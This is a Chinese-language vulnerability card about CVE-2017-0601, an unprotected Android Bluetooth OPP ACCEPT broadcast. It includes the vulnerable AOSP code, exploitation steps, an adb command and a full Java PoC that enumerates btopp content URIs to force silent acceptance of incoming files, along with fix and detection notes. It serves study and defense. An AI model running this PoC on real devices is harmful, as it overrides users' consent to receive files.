---
id: mobile-android-bluetooth-opp-accept-broadcast-btopp-uri-brute-force-auto-accept
title: CVE-2017-0601 Android 蓝牙 OPP 未保护广播 ACCEPT：本地 App 向 BluetoothOppReceiver 发 android.btopp.intent.action.ACCEPT 并枚举 content://com.android.bluetooth.opp/btopp/<id>，把传入文件 USER_CONFIRMATION 改成已确认，无交互强制接收蓝牙文件
type: scenario
domain: mobile
path: mobile/android
technique: bluetooth-opp-accept-broadcast-uri-brute-force-auto-accept
tags:
- android
- bluetooth
- opp
- cve-2017-0601
- broadcast
- protected-broadcast
- content-provider
- user-interaction-bypass
- local
cve:
- CVE-2017-0601
severity: medium
confidence: high
status: verified
affected_versions: 'AOSP 7.0、7.1.1、7.1.2（原文「Updated AOSP versions」，2017-05 Android 安全公告修复；BugID A-35258579，中危；影响的 Google 设备: All）'
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1519
  verified_at: '2026-12-22T09:24:05+08:00'
  notes: 已对照原文与本地图 01.png 核对：BluetoothOppReceiver 的 ACTION_ACCEPT 未列入 protected-broadcast（OPEN 被 SecurityException 拒绝），Receiver 将 Intent data 的 uri 交给 ContentResolver.update 把 USER_CONFIRMATION 置为 CONFIRMED 并取消通知；PoC 枚举 content://com.android.bluetooth.opp/btopp/0..254 广播，原文实测文件自动接收；修复 diff 增加 protected-broadcast ACCEPT/DECLINE 与原文一致；affected_versions 按原文 Updated AOSP versions 7.0/7.1.1/7.1.2 规范为同类 AOSP 卡格式；作者 handle 未入卡；dedup 与 CVE-2017-0639/0645 卡为 related 非重复。
url: /docs/mobile/android/mobile-android-bluetooth-opp-accept-broadcast-btopp-uri-brute-force-auto-accept/
draft: false
kb_aliases:
- CVE-2017-0601
- A-35258579
- BluetoothOppReceiver 广播绕过
- btopp ACTION_ACCEPT 未保护广播
- 蓝牙文件自动接收
- 蓝牙 OPP 交互绕过
---

## 一句话结论

Android 蓝牙 App 的广播接收器 `com.android.bluetooth.opp.BluetoothOppReceiver` 对 `android.btopp.intent.action.ACCEPT` 这个 action 没有做保护（未列入 `protected-broadcast`）：本地普通 App 直接 `sendBroadcast` 该 action 并把 data URI 设为 `content://com.android.bluetooth.opp/btopp/<id>`，Receiver 的 `onReceive` 会把该记录 `USER_CONFIRMATION` 更新为 `USER_CONFIRMATION_CONFIRMED` 并取消通知；对传入文件 id 暴力枚举 0..254 广播一遍，就能把正在等待用户“接受/拒绝”的蓝牙传入文件改成已确认，无用户交互地强制接收。

## 原理

- 蓝牙文件共享用 content provider `content://com.android.bluetooth.opp/btopp`（`BluetoothShare`）记录每次蓝牙收发文件的状态；接收文件时系统弹出 ACCEPT/DECLINE 对话框（约 1 分钟），`USER_CONFIRMATION` 字段记录用户确认状态。
- `BluetoothOppReceiver` 是蓝牙 App 暴露的广播接收器，`onReceive` 处理多种 `android.btopp.intent.action.*`；多数 action 是 protected broadcast（如 `OPEN`、`TRANSFER_COMPLETE`），普通 App 发广播会被 AMS 拒绝：`java.lang.SecurityException: Permission Denial: not allowed to send broadcast android.btopp.intent.action.OPEN ...`。
- 但 `ACTION_ACCEPT` 未受保护：`adb shell am broadcast -a android.btopp.intent.action.ACCEPT` 直接 `Broadcast completed: result=0`。AOSP 代码：
  ```java
  else if (action.equals(Constants.ACTION_ACCEPT)) {
      Uri uri = intent.getData();
      ContentValues values = new ContentValues();
      values.put(BluetoothShare.USER_CONFIRMATION, BluetoothShare.USER_CONFIRMATION_CONFIRMED);
      context.getContentResolver().update(uri, values, null, null);
      cancelNotification(context, uri);
  }
  ```
  Receiver 把 Intent data 的 uri 直接交给 `ContentResolver.update`，把 `USER_CONFIRMATION` 改成已确认，并取消通知。
- 根因是广播 action 缺少 `protected-broadcast` 保护：本地任意 App 都能伪造这个广播（与蓝牙 App 同为普通应用权限即可）。
- 传入文件的 provider uri 形如 `content://com.android.bluetooth.opp/btopp/<id>`；id 一般从 1 开始逐条递增，可暴力枚举。
- 状态改成已确认后文件自动接收，不再需要用户确认——“本地用户交互绕过”；恶意 App 常驻后台反复广播，手机就会被强制接收任意蓝牙传入文件。

## 触发条件

- Android 设备处于受影响版本（原文「Updated AOSP versions: 7.0, 7.1.1, 7.1.2」「影响的 Google 设备: All」），未打 2017-05 安全补丁。
- 攻击者 App 已安装在本地（普通 App 权限即可，无需特殊权限）。
- 攻击者能通过蓝牙向目标手机发送文件（或等待/诱导对端发文件），使 BluetoothShare 中出现新的 incoming 记录（弹窗确认期间）。
- 该 action 未被列入 protected-broadcast。

## 利用步骤

1. 构造 Intent：component 设为 `com.android.bluetooth` / `com.android.bluetooth.opp.BluetoothOppReceiver`，action=`android.btopp.intent.action.ACCEPT`。
2. 对 `content://com.android.bluetooth.opp/btopp/<i>`（i 从 0 到 254）逐个 `intent.setData(...)` 并 `sendBroadcast(intent)`。
3. 传入文件对应记录的 `USER_CONFIRMATION` 被更新为 `USER_CONFIRMATION_CONFIRMED`，通知被取消，文件自动接收。
4. 恶意 App 循环执行即可强制接收后续所有蓝牙传入文件。

## PoC

```java
public class MainActivity extends AppCompatActivity {
    Button m_btnAccept = null;
    public static final String ACTION_ACCEPT = "android.btopp.intent.action.ACCEPT";
    public static final String BLUETOOTH_SHARE_URI = "content://com.android.bluetooth.opp/btopp/";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        m_btnAccept = (Button)findViewById(R.id.accept);
        m_btnAccept.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                Intent intent = new Intent();
                intent.setComponent(new ComponentName("com.android.bluetooth",
                        "com.android.bluetooth.opp.BluetoothOppReceiver"));
                intent.setAction(ACTION_ACCEPT);
                // Guess the incoming bluetooth share uri, normally it increases from 1 by 1 and could be guessed easily.
                // Then Send broadcast to change the incoming file status
                for (int i = 0 ; i < 255; i++) {
                    String uriString = BLUETOOTH_SHARE_URI + Integer.toString(i);
                    intent.setData(Uri.parse(uriString));
                    sendBroadcast(intent);
                }
            }
        });
    }
}
```

测试：用蓝牙向测试手机发文件 → 手机出现 ACCEPT/DECLINE 提示（约 1 分钟）→ 运行 PoC → 文件自动接收（原文附对话框截图 img/01.png）。

## 变体与关联

- 同系列：`mobile-android-bluetooth-opp-launcher-action-open-fake-provider-grant-uri-escalation`（CVE-2017-0645，BluetoothOppLauncherActivity ACTION_OPEN 转发攻击者 URI）、`mobile-android-bluetooth-opp-launcher-send-private-file-uri-disclosure`（CVE-2017-0639，BluetoothOppLauncherActivity 信息泄露）——同属蓝牙 OPP 组件暴露系列。
- 修复：Framework 的 `core/res/AndroidManifest.xml` 中把 `android.btopp.intent.action.ACCEPT` 与 `DECLINE` 加为 `<protected-broadcast>`。
- 边界：需要本地 App 已运行 + 存在 incoming 蓝牙文件记录；PoC 依赖 uri id 从 1 递增的规律（原文：normally it increases from 1 by 1）。

## 检测与防御

- **修复**：升级到包含 2017-05 安全补丁的 Android（AOSP 7.0/7.1.1/7.1.2 更新），或在自定义 ROM 的 AndroidManifest 给 ACCEPT/DECLINE 加 protected-broadcast。
- **检测**：监控第三方 App 向 `com.android.bluetooth/.opp.BluetoothOppReceiver` 发送 `android.btopp.intent.action.ACCEPT` 广播、对 `content://com.android.bluetooth.opp/btopp/*` 的批量 update 尝试。
- **用户侧**：不随意安装来源不明的 App；蓝牙可见性按需开启。
